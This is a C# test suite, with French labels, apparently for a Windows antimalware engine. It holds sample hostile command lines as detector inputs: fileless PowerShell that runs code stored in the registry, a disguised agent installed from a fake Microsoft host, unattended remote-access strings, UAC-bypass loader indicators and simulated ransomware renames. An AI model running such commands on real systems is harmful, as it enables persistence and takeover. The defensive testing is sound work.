        int Worst(List<(PersistenceChange Change, bool Certain)> read) => read.Max(r => PersistenceAnalyzer.Evaluate(r.Change, engine, options).Score);
        try
        {
            var ten = Read(Path.Combine(windows, "System32", S("Windows", "Power", "Shell"), "v1.0", module), verify);
            truth("Signatures : Windows 10", ten.Count == 2 && Worst(ten) == 0, "réglage d'origine, aucune remarque");
            var other = Read(Path.Combine(windows, "System32", "NouvelleVersion", module), verify);
            truth("Signatures : rangée ailleurs dans Windows (version inconnue)", Worst(other) >= options.MaliciousThreshold && other.All(r => !r.Certain), "signalé, jamais réécrit d'office");
            var renamed = Read(module, verify + "2");
            truth("Signatures : seule la fonction est inconnue", Worst(renamed) >= options.MaliciousThreshold && renamed.All(r => !r.Certain), "signalé, jamais réécrit d'office");
            string genuine = Shields.PersistenceShield.WindowsModule(module, wow: false) ?? "";
            string elsewhere = Path.Combine(Path.GetPathRoot(windows)!, "Essai", module), always = S("Dbg", "Ui", "Continue");
            var swapped = new[] { Path.Combine(windows, "System32", S("nt", "dll.dll")), elsewhere, Path.Combine(windows, "Temp", module) }.Select(l => Read(l, always)).ToList();
            truth("Signatures : bibliothèque remplacée", File.Exists(genuine) && swapped.All(s => Worst(s) >= options.MaliciousThreshold && s.All(r => r.Certain) && s.Any(r => r.Change.Expected == genuine)),
                "remise en place, avec le vrai chemin de ce PC");
            truth("Signatures : le fichier jugé est le bon", PersistenceAnalyzer.Evaluate(swapped[1].First(r => r.Change.Name == "Dll").Change, engine, options).Target == elsewhere, "chemin complet");
        }
        finally
        {
            Microsoft.Win32.Registry.CurrentUser.DeleteSubKeyTree(trial, throwOnMissingSubKey: false);
        }

        var hidden = Shields.PersistenceShield.CurrentEntries().Where(c => c.Label == "Vérification des signatures de Windows").ToList();
        truth("Signatures : ce PC", hidden.Count >= 30 && hidden.All(c => PersistenceAnalyzer.Evaluate(c, engine, options).Score == 0), $"{hidden.Count} valeurs lues, toutes d'origine");

        // Virus « sans fichier » (labo 18/12, #59) : le démarrage lance PowerShell par une variable inventée et lit son code dans le registre.
        var fileless = Judge(PersistenceKind.CommandList, "Clé Run (utilisateur)", @"HKU\S-1-5-21-0-0-0-1001\Software\Microsoft\Windows\CurrentVersion\Run",
            S("%ESSAIX% -w 1 $c=(Get-Item", "Property -Path 'HKCU:\\SOFTWARE\\Essai\\').Valeur;%ESSAIX% ($c)"), score: 0);
        truth($"Démarrage : code lu dans le registre puis exécuté ({fileless.Score})", fileless.Score >= options.MaliciousThreshold, "bloqué");
        var install = Judge(PersistenceKind.CommandList, "Clé Run (utilisateur)", @"HKU\S-1-5-21-0-0-0-1001\Software\Microsoft\Windows\CurrentVersion\Run",
            Path.Combine(Environment.SystemDirectory, "notepad.exe"), score: 0);
        truth($"Démarrage : programme ordinaire ({install.Score})", install.Score < options.SuspiciousThreshold, "aucune remarque");
        truth("Dossier de Windows : racine", PersistenceAnalyzer.IsWindowsFolder(Path.Combine(windows, "essai.exe")), "reconnu");
        truth("Dossier de Windows : Program Files\\Windows NT", PersistenceAnalyzer.IsWindowsFolder(Path.Combine(x86, "Windows NT", "essai.exe")), "reconnu");
        truth("Dossier de Windows : logiciel d'un éditeur", !PersistenceAnalyzer.IsWindowsFolder(Path.Combine(x86, "Essai", "essai.exe")), "non");
        truth("Dossier de Windows : Temp", !PersistenceAnalyzer.IsWindowsFolder(Path.Combine(windows, "Temp", "essai.exe")), "non (déjà « à risque »)");
        truth("Extension trompeuse : .tmp", PersistenceAnalyzer.IsDisguisedExtension(".tmp"), "reconnue");
        truth("Extension trompeuse : .exe, .dll, sans extension", !PersistenceAnalyzer.IsDisguisedExtension(".exe") &&
            !PersistenceAnalyzer.IsDisguisedExtension(".dll") && !PersistenceAnalyzer.IsDisguisedExtension(""), "non");
        string fakeProgram = Path.Combine(Path.GetTempPath(), $"rempart-essai-{Guid.NewGuid():N}.dat");
        try
        {
            File.WriteAllBytes(fakeProgram, new byte[] { (byte)'M', (byte)'Z', 0, 0 });
            truth("Programme rebaptisé .dat : en-tête reconnu", PersistenceAnalyzer.LooksLikeProgram(fakeProgram), "MZ");
            File.WriteAllText(fakeProgram, "texte");
            truth("Vrai fichier .dat", !PersistenceAnalyzer.LooksLikeProgram(fakeProgram), "pas un programme");
        }
        finally
        {
            File.Delete(fakeProgram);
        }

        var fakeTask = Judge(PersistenceKind.ScheduledTask, "Tâche planifiée (répétée, compte SYSTEM)", @"\Microsoft\Windows\.NET Framework\Essai",
            @"""C:\Users\Public\Music\essai\essai.exe""", score: 20);
        truth($"Tâche déguisée en tâche de Windows ({fakeTask.Score})", fakeTask.Score >= options.MaliciousThreshold, "bloquée");
        var realTask = Judge(PersistenceKind.ScheduledTask, "Tâche planifiée (répétée, compte SYSTEM)", @"\Microsoft\Windows\Essai",
            Path.Combine(Environment.SystemDirectory, "svchost.exe") + " -k netsvcs", score: 20);
        truth($"Tâche de Windows ordinaire ({realTask.Score})", realTask.Score < options.SuspiciousThreshold, "aucune remarque");

        // Téléchargements par script : réglage.
        var strict = new AppSettings { ScriptDownloads = TransferPolicy.Block };
        truth("Réglage : revenir à « Surveiller » affaiblit la protection", SelfDefense.Citadel.Weakens(strict, new AppSettings()), "code exigé");
    }

    /// <summary>Installateurs : programme honnête détourné par un fichier de données, programme suspect aussitôt lancé.</summary>
    private static void InstallerTests(Action<string, bool, string> truth)
    {
        var box = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "Outil.exe", "Petit07.cache", "notice.txt", "outil.dll" };
        truth("Installateur : outil lancé avec un fichier de données caché", Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier(
            "cmd /c start \"\" \"Outil.exe\" \"Petit07.cache\"", box) is { Program: "Outil.exe", Data: "Petit07.cache" } &&
            Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier("\"C:\\Windows\\System32\\cmd.exe\" /c start Outil.exe Petit07.cache", box) is not null, "reconnu");
        truth("Installateur : logiciel lancé en fin d'installation", Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier("cmd /c start \"\" \"Outil.exe\"", box) is null &&
            Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier("cmd /c start \"\" \"Outil.exe\" \"notice.txt\"", box) is null &&
            Rempart.Core.Engine.Containers.InstallerLaunch.DataCarrier("cmd /c start \"\" \"Outil.exe\" \"--premier\"", box) is null, "pas accusé");
        var run = new[] { new Rempart.Core.Engine.Containers.ContainerCommand("Lancer", "x", "\"C:\\Program Files\\Essai\\outil_3.exe\"") };
        truth("Installateur : programme du paquet lancé aussitôt", Rempart.Core.Engine.Containers.InstallerLaunch.Starts(run, "outil_3.exe") &&
            !Rempart.Core.Engine.Containers.InstallerLaunch.Starts(run, "til_3.exe") && !Rempart.Core.Engine.Containers.InstallerLaunch.Starts(run, "autre.exe"), "nom entier seulement");
        int held = ScanEngine.SignedScore(70, true);
        truth($"Installateur signé qui lance un programme suspect ({held})", held is >= 50 and < 80 && ScanEngine.SignedScore(100, true) < 80 && ScanEngine.SignedScore(100, false) < 50,
            "alerte, jamais la quarantaine ; sans ce lancement, la signature garde tout son poids");
    }

    /// <summary>Programme qui se recopie et s'inscrit au démarrage ; bibliothèques piégées près d'une copie d'un programme de Windows.</summary>
    /// <summary>Faux noms de Windows, faux sites de Microsoft, code lu dans le registre, variables inventées.</summary>
    private static void DisguiseTests(ScanEngine engine, Action<string, bool, string> truth)
    {
        const string agent = @"C:\Program Files\Application\islass.exe";
        var fake = CommandLineAnalyzer.Analyze(engine.Rules, agent, $"\"{agent}\" install -s https://agent.microsoftsigner.invalid -t 1", @"C:\Windows\System32\msiexec.exe");
        truth($"Agent déguisé : faux nom de Windows et faux site de Microsoft ({fake.Score})", fake.Score >= 80 && fake.Findings.Any(f => f.RuleId == "CMD.TYPOSQUAT") &&
            fake.Findings.Any(f => f.RuleId == "CMD.FAKEHOST"), "bloqué");
        truth("Sites de Microsoft", CommandLineAnalyzer.FakeMicrosoftSite("outil.exe --url https://login.microsoftonline.com/common") is null &&
            CommandLineAnalyzer.FakeMicrosoftSite("outil.exe https://www.microsoft.com/fr-fr https://example.com/microsoft") is null &&
            CommandLineAnalyzer.FakeMicrosoftSite("outil.exe -f C:\\x\\Microsoft.CSharp.dll") is null &&
            CommandLineAnalyzer.FakeMicrosoftSite("outil.exe https://mise-a-jour.microsoft-support.invalid:8443/x") == "microsoft-support.invalid", "seul le faux est reconnu");
        truth("Code lu dans le registre", CommandLineAnalyzer.RunsRegistryCode(S("power", "shell -w 1 $x=(gp HKCU:\\Software\\Essai).a;ie", "x $x")) &&
            !CommandLineAnalyzer.RunsRegistryCode(S("power", "shell -NoProfile -Command \"(Get-Item", "Property 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion').ProductName\"")) &&
            !CommandLineAnalyzer.RunsRegistryCode(S("power", "shell -Command \"$p=(Get-Item", "Property HKLM:\\SOFTWARE\\Essai).Dossier; Start-Process $p\"")), "exécuté : oui ; simplement lu : non");
        truth("Variable inventée dans le compte de l'utilisateur", PersistenceAnalyzer.ExpandUserVariables("%TORO% -w 1 %SystemRoot%", n => n == "TORO" ? "C:\\x\\p.exe" : null) == "C:\\x\\p.exe -w 1 %SystemRoot%" &&
            PersistenceAnalyzer.ExpandUserVariables("%INCONNUE% a", _ => null) == "%INCONNUE% a", "remplacée par sa valeur");
        truth("Installateur signé qui lance un programme déguisé", ScanEngine.SignedScore(120, true) == 60 && ScanEngine.SignedScore(120, false) <= 45, "alerte, jamais la quarantaine");
    }

    private static void SelfInstallTests(Action<string, bool, string> truth)
    {
        // Labo du 18/12 au soir : noms tirés au hasard, installateurs qui livrent leur interpréteur, prise de contrôle à distance.
        truth("Nom tiré au hasard", new[] { "xHD7n564", "wmj5id1y", "jjkosRHCgziz", "xve25vsxweoept7g1pjys8qi9f" }.All(NameShape.LooksRandom) &&
            !new[] { "postinstall", "Microsoft", "installer", "keyboard", "Qt5Quick", "node_modules", "Malwarebytes", "vcruntime140", "d41d8cd98f00b204e9800998ecf8427e", "helper" }.Any(NameShape.LooksRandom),
            "« xHD7n564 » oui, « postinstall » non");
        var parts = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "node.exe", "abc.js", "outil.exe" };
        truth("Installateur qui livre son interpréteur", InstallerLaunch.OwnInterpreter("node.exe \"abc.js\"", parts) is { Data: "abc.js" } &&
            InstallerLaunch.OwnInterpreter("node.exe \"ailleurs.js\"", parts) is null && InstallerLaunch.OwnInterpreter("outil.exe \"abc.js\"", parts) is null, "node.exe et son script, tous deux dans la boîte");
        ContainerCommand Start(string line) => new("clé Run", "", line);
        truth("Installateur qui inscrit un script au démarrage", InstallerLaunch.ScriptAtStartup([Start("\"C:\\Program Files\\Essai\\essai.exe\" --reduit")]) is null &&
            InstallerLaunch.ScriptAtStartup([Start("wscript.exe //B //Nologo \"C:\\x\\lance.vbs\" \"C:\\x\\helper.exe\"")]) is not null, "un script oui, un programme non");
        truth("Prise de contrôle à distance", RemoteControl.Unattended("\"C:\\x\\Client.exe\" \"?e=Access&y=Guest&h=203.0.113.7&p=443&s=1\"") is { Host: "203.0.113.7" } &&
            RemoteControl.Unattended("?h=203.0.113.7&amp;p=8041&amp;k=BgIA&amp;e=Access&amp;y=Guest") is not null && RemoteControl.Unattended("?e=Access&y=Guest&h=assistance.essai.invalid&p=443") is { Named: true } &&
            RemoteControl.Unattended("?e=Access&y=Guest&h=assistance&p=443") is null && RemoteControl.Unattended("?e=Access&y=Guest&h=srv.local&p=443") is null &&
            RemoteControl.Unattended("?e=Support&y=Guest&h=assistance.essai.invalid&p=443") is null &&
            RemoteControl.Unattended("?e=Access&y=Guest&h=192.168.1.4&p=443") is null && RemoteControl.Unattended("?e=Support&y=Guest&h=203.0.113.7&p=443") is null,
            "accès permanent vers une adresse publique ; un nom de site ne compte que pour un fichier venu d'Internet");
        const string dropped = @"C:\Users\essai\AppData\Local\xHD7n564\wmj5id1y\jjkosRHCgziz.vbs", ordinary = @"C:\Users\essai\AppData\Local\Essai\lance.vbs";
        truth("Script venu d'Internet inscrit au démarrage", PersistenceShield.ScriptClues(dropped, "postinstall.cmd", 1) is { Weight: >= 30 } && PersistenceShield.ScriptClues(dropped, null, 2) is { Weight: >= 30 } &&
            PersistenceShield.ScriptClues(dropped, null, 1) is { Weight: < 30 } && PersistenceShield.ScriptClues(ordinary, null, 1) is null, "deux indices pour l'annuler, un seul pour prévenir");

        const string wscript = @"C:\Windows\System32\wscript.exe", inDownloads = @"C:\Users\essai\Downloads\lance.vbs";
        truth("Programmes liés à un script malveillant", PersistenceShield.WorksWith(wscript, "wscript.exe //B \"" + dropped + "\"", dropped) &&
            PersistenceShield.WorksWith(@"C:\Users\essai\AppData\Local\xHD7n564\wmj5id1y\helper.exe", "helper.exe", dropped) &&
            !PersistenceShield.WorksWith(@"C:\Windows\System32\notepad.exe", "notepad.exe \"" + dropped + "\"", dropped) &&
            PersistenceShield.WorksWith(wscript, "wscript.exe \"" + inDownloads + "\"", inDownloads) &&
            !PersistenceShield.WorksWith(wscript, "wscript.exe \"C:\\Users\\essai\\Downloads\\autre.vbs\"", inDownloads) &&
            !PersistenceShield.WorksWith(@"C:\Users\essai\Downloads\jeu.exe", "jeu.exe", inDownloads), "son dossier, jamais les autres fichiers de Téléchargements");

        // Écran de connexion, accès à Internet, autorités : ce PC doit passer sans bruit.
        string systemDir = Environment.SystemDirectory;
        var checker = new TrustVerifier();
        truth("Outils de l'écran de connexion : ceux de ce PC sont les vrais", PersistenceShield.LoginTools
            .Select(n => Path.Combine(systemDir, n)).Where(File.Exists).All(p => PersistenceShield.LoginDoor(PersistenceShield.TrueName(p), checker.Verify(p).Level) is null), "");
        truth("Outil de l'écran de connexion remplacé par une invite de commandes", PersistenceShield.LoginDoor(PersistenceShield.TrueName(Path.Combine(systemDir, S("cm", "d.exe"))), TrustLevel.Microsoft) is not null &&
            PersistenceShield.LoginDoor(null, TrustLevel.Unsigned) is not null && PersistenceShield.LoginDoor("sr", TrustLevel.Unknown) is null, "vrai nom écrit dans le fichier, pas celui du fichier");
        var forced = PersistenceShield.ForcedSettings("{ \"*\": { \"installation_mode\": \"allowed\" }, \"abc\": { \"installation_mode\": \"force_installed\", \"update_url\": \"https://exemple.invalid/u.xml\" }, \"def\": 3 }");
        truth("Extensions imposées au navigateur : règle écrite en JSON", forced.Count == 1 && forced[0] == ("abc", "https://exemple.invalid/u.xml") && PersistenceShield.ForcedSettings("{ abîmé").Count == 0 &&
            PersistenceShield.ForcedSettings(null).Count == 0, "");
        truth("Extensions imposées au navigateur : magasin officiel ou inconnu", PersistenceShield.FromStore("") && PersistenceShield.FromStore("https://clients2.google.com/service/update2/crx") &&
            PersistenceShield.FromStore("https://edge.microsoft.com/extensionwebstorebase/v1/crx") && !PersistenceShield.FromStore("https://notgoogle.com/a") && !PersistenceShield.FromStore("file:///C:/a.crx") &&
            !PersistenceShield.FromStore("http://clients2.google.com/a"), "");
        truth("Accès à Internet détourné", PersistenceShield.Proxy("1", "192.0.2.7:8080", null) == "192.0.2.7:8080" && PersistenceShield.Proxy("0", "192.0.2.7:8080", null) == "" &&
            PersistenceShield.Proxy(null, null, "http://192.0.2.7/a.pac") == "http://192.0.2.7/a.pac" && PersistenceShield.Proxy(null, null, null) == "", "réglage éteint : rien");
        truth("Autorité lue dans la liste de Windows", PersistenceShield.Certificate([3, 0, 0, 0, 1, 0, 0, 0, 2, 0, 0, 0, 9, 9, 32, 0, 0, 0, 1, 0, 0, 0, 3, 0, 0, 0, 7, 8, 9]) is [7, 8, 9] &&
            PersistenceShield.Certificate([32, 0, 0, 0, 1, 0, 0, 0, 255, 255, 255, 127, 1]) is null, "longueur mensongère refusée");
        truth("Comptes de personnes : PC, domaine et comptes professionnels", UserProfiles.IsPerson("S-1-5-21-1-2-3-1001") && UserProfiles.IsPerson("S-1-12-1-1-2-3-4") &&
            !UserProfiles.IsPerson("S-1-5-18") && !UserProfiles.IsPerson("S-1-5-90-0-1"), "");

        truth("Nom qui imite Windows", PersistenceAnalyzer.IsWindowsLikeName(@"C:\Users\essai\AppData\Roaming\windows.exe") &&
            PersistenceAnalyzer.IsWindowsLikeName(@"C:\Users\essai\AppData\Roaming\WindowsUpdate.exe") &&
            !PersistenceAnalyzer.IsWindowsLikeName(@"C:\Users\essai\AppData\Roaming\Essai\essai.exe"), "« windows.exe » oui, « essai.exe » non");
        string folder = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Rempart-Copie-" + Environment.ProcessId);
        try
        {
            Directory.CreateDirectory(folder);
            string first = Path.Combine(folder, "facture.exe"), copy = Path.Combine(folder, "windows.exe"), other = Path.Combine(folder, "autre.exe");
            File.WriteAllBytes(first, [1, 2, 3, 4]);
            File.WriteAllBytes(copy, [1, 2, 3, 4]);
            File.WriteAllBytes(other, [4, 3, 2, 1]);
            var tracker = new Core.ProcessTracker(new TrustVerifier());
            var launched = tracker.OnStart(910_001, 910_000, first, DateTime.UtcNow);
            string? Hash(string p) => Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(File.ReadAllBytes(p)));
            var now = DateTime.UtcNow;
            truth("Copie inscrite au démarrage : source retrouvée", PersistenceShield.CopySource(copy, 4, [launched], Hash, _ => true, now) == launched, "même contenu, autre endroit");
            truth("Copie inscrite au démarrage : cas ordinaires", PersistenceShield.CopySource(other, 4, [launched], Hash, _ => true, now) is null &&
                PersistenceShield.CopySource(copy, 4, [launched], Hash, _ => false, now) is null && PersistenceShield.CopySource(first, 4, [launched], Hash, _ => true, now) is null &&
                PersistenceShield.CopySource(copy, 4, [launched], Hash, _ => true, now.AddHours(2)) is null, "autre contenu, pas venu d'Internet, pas une copie, ou trop ancien");

            string trap = Path.Combine(folder, "version.dll");
            File.WriteAllBytes(trap, [0]);
            File.WriteAllBytes(Path.Combine(folder, "essai-rempart.dll"), [0]);
            var found = ProcessShield.SideLoaded(folder, _ => TrustLevel.Unsigned);
            truth("Bibliothèque piégée près d'une copie de Windows", found.Count == 1 && found[0] == trap && ProcessShield.SideLoaded(folder, _ => TrustLevel.Signed).Count == 0,
                "seulement celle qui porte le nom d'une bibliothèque de System32, sans signature");
        }
        finally
        {
            try
            {
                Directory.Delete(folder, recursive: true);
            }
            catch (IOException)
            {
                // dossier d'essai, sans importance
            }
        }
    }

    /// <summary>
    /// Programme qui se présente comme un outil de Windows (labo du 27/12, n° 55). Les vrais outils de Windows servent de témoins : jugés
    /// comme s'ils n'étaient pas signés (copiés d'une autre version de Windows), aucun ne doit être accusé.
    /// </summary>
    private static void DisguisedTools(Action<string, bool, string> truth, ScanEngine engine, ScanOptions options)
    {
        var accused = new List<string>();
        int tools = 0;
        foreach (string tool in Directory.EnumerateFiles(Environment.SystemDirectory, "*.exe"))
        {
            try
            {
                using var stream = new FileStream(tool, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete);
                if (stream.Length < 3_000_000 && PeAnalyzer.Parse(stream) is { } pe)
                {
                    tools++;
                    if (WindowsDisguise.Examine(pe, tool) is not null)
                    {
                        accused.Add($"{Path.GetFileName(tool)} ({pe.PdbPath ?? "sans marque"})");
                    }
                }
            }
            catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
            {
                // réservé au système
            }
        }

        truth($"Vrais outils de Windows, même sans leur signature ({tools})", tools > 100 && accused.Count <= tools / 100, accused.Count == 0 ? "aucun accusé" : string.Join(", ", accused));

        string folder = Path.Combine(Path.GetTempPath(), $"rempart-outils-{Environment.ProcessId}");
        Directory.CreateDirectory(folder);
        try
        {
            byte[] real = File.ReadAllBytes(Path.Combine(Environment.SystemDirectory, "winver.exe"));
            int mark = real.AsSpan().IndexOf("winver.pdb"u8);
            string copy = Path.Combine(folder, "copie.exe"), fake = Path.Combine(folder, "faux.exe");
            File.WriteAllBytes(copy, real);
            "Lanceu"u8.CopyTo(real.AsSpan(mark));
            File.WriteAllBytes(fake, real);
            bool Accused(string path) => engine.ScanFile(path, options).Findings.Any(f => f is { RuleId: WindowsDisguise.RuleId, Score: >= 50 });
            truth("Programme déguisé en outil de Windows", mark > 0 && Accused(fake) && !Accused(copy), "l'autre, vrai outil de Windows copié ailleurs, reste tranquille");
            truth("Ni Windows ni Microsoft", !WindowsDisguise.ClaimsWindows(8, 5, 0, "curl, https://curl.se/", "The curl executable") && !WindowsDisguise.ClaimsWindows(10, 0, 3, "Essai SARL", "Essai") &&
                WindowsDisguise.ClaimsWindows(10, 0, 26100, "", "CleanMgr"), "un outil d'un autre éditeur peut porter le même nom");

            // Chargeur .NET caché : les trois indices ensemble, en mémoire seulement.
            byte[] With(params string[] texts) => [.. real, .. Encoding.Unicode.GetBytes(string.Join('\0', texts))];
            bool Loader(byte[] data) => engine.ScanBuffer(data, "outil.exe", options).Findings.Any(f => f.RuleId == "EVASION.CLR.ELEVATE");
            string scan = S("am", "si.dll"), raise = S("Computer", "Defaults.exe"), host = S("msco", "ree.dll");
            truth("Chargeur .NET caché qui vise les droits d'administrateur", Loader(With(scan, raise, host)) && !Loader(With(scan, host)) && !Loader(With(raise, host)), "il faut les trois indices");
        }
        finally
        {
            Directory.Delete(folder, recursive: true);
        }
    }

    /// <summary>
    /// Documents renommés : le noyau donne le NOUVEAU nom (vu en vrai le 27/12/2026). Le compteur est essayé tel quel, avec des
    /// chemins inventés : aucun fichier touché, aucun processus visé.
    /// </summary>
    private static void RenamedDocuments(Action<string, bool, string> truth)
    {
        using var core = new ProtectionEngine(Microsoft.Extensions.Logging.Abstractions.NullLoggerFactory.Instance);
        var shield = core.RansomwareShield;
        var start = new DateTime(2026, 12, 27, 14, 0, 0, DateTimeKind.Utc);
        int pid = 900_000;
        (int Fast, int Slow) Play(int id, int files, double everySeconds, Func<int, string> name)
        {
            pid++;
            int fast = 0, slow = 0;
            for (int i = 0; i < files; i++)
            {
                var (f, s) = shield.Count(id, pid, @"\Device\HarddiskVolume3\Users\essai\Documents\" + name(i), start.AddSeconds(i * everySeconds), out _);
                (fast, slow) = (Math.Max(fast, f), Math.Max(slow, s));
            }

            return (fast, slow);
        }

        var locked = Play(27, 15, 0.3, i => $"rapport-{i}.docx.locked");
        truth($"Rançongiciel : 15 documents renommés « .docx.locked » ({locked.Fast})", locked.Fast >= 30, "arrêté dès le quinzième");
        var written = Play(30, 15, 0.3, i => $"rapport-{i}.docx.locked");
        truth($"Rançongiciel : créés au lieu d'être renommés ({written.Fast})", written.Fast == locked.Fast, "même poids qu'avant");
        var patient = Play(27, 40, 12, i => $"photo-{i}.jpg.x9k2");
        truth($"Rançongiciel lent : un document renommé toutes les 12 secondes ({patient.Slow})", patient is { Fast: 0, Slow: >= 30 }, "reconnu sur dix minutes");
        var saved = Play(27, 60, 0.05, i => $"photo-{i}.jpg.bak");
        truth("Copies de sauvegarde « .jpg.bak »", saved is { Fast: 0, Slow: 0 }, "ignorées");
        var packed = Play(27, 60, 0.05, i => $"donnees-{i}.json.gz");
        truth("Fichiers compressés « .json.gz »", packed is { Fast: 0, Slow: 0 }, "ignorés");
        var unknown = Play(27, 60, 0.05, i => $"brouillon-{i}.data");
        truth("Fichiers qui n'étaient pas des documents", unknown is { Fast: 0, Slow: 0 }, "ignorés");
        var twice = Play(27, 60, 0.05, _ => "rapport.docx.locked");
        truth($"Le même document renommé soixante fois ({twice.Fast})", twice.Fast < 15, "compté une fois");

        // Nom entièrement changé : rien dans le nouveau nom ne dit que c'était un document ; l'auteur est retrouvé par ce nom.
        string[] names = Enumerable.Range(0, 20).Select(i => $@"\Device\HarddiskVolume3\Users\essai\Documents\{i:x8}.q7z1").ToArray();
        for (int i = 0; i < names.Length; i++)
        {
            shield.Count(27, i < 16 ? 910_001 : 910_002, names[i], start, out _);
        }

        truth("Rançongiciel qui change tout le nom : son auteur", shield.RenamerOf(names) == 910_001, "désigné");
        truth("Rançongiciel : auteur trop peu vu", shield.RenamerOf(names.Skip(16)) == -1 && shield.RenamerOf(new[] { "inconnu" }) == -1, "personne n'est accusé");
    }
}
